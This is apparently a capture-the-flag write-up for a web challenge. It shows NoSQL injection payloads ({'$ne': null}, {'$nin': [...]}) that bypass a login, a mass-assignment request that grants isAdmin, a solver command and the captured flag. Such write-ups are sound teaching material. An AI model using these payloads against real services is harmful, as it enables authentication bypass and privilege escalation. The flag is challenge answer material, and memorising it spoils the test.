# NOSQL-INjection

## Category

Web

## Summary

The note app used NoSQL-style queries even though the prompt joked about
PostgreSQL. The login endpoint accepted operator objects, so a password filter
like `{"$ne": null}` bypassed authentication. After logging in as the hidden
system account, the profile update endpoint allowed mass assignment of
`username` and `isAdmin`. Renaming the hidden user bypassed the admin list
redaction and revealed the `flag` field.

## Reproduction

Run the solver with a fresh CTFd authorization value:

```bash
CTFD_AUTHORIZATION='ctfd_...' python3 Web/Chall/NOSQL-INjection/solve.py
```

The important requests are:

```json
{"username":{"$nin":["janedoe","notadmin","dennieisdaneth"]},"password":{"$ne":null}}
```

Then:

```json
{"username":"visiblehuh","name":"System Account","email":"system@indigonotes.io","isAdmin":true,"status":"active"}
```

Finally log in as `visiblehuh` with:

```json
{"username":"visiblehuh","password":{"$ne":null}}
```

Requesting `/api/users` now returns the renamed hidden record with its flag.

## Flag

```text
MPTC{mforst3r1ng_n0sql_1nj3ct10n_in_2026_97745cd52}
```
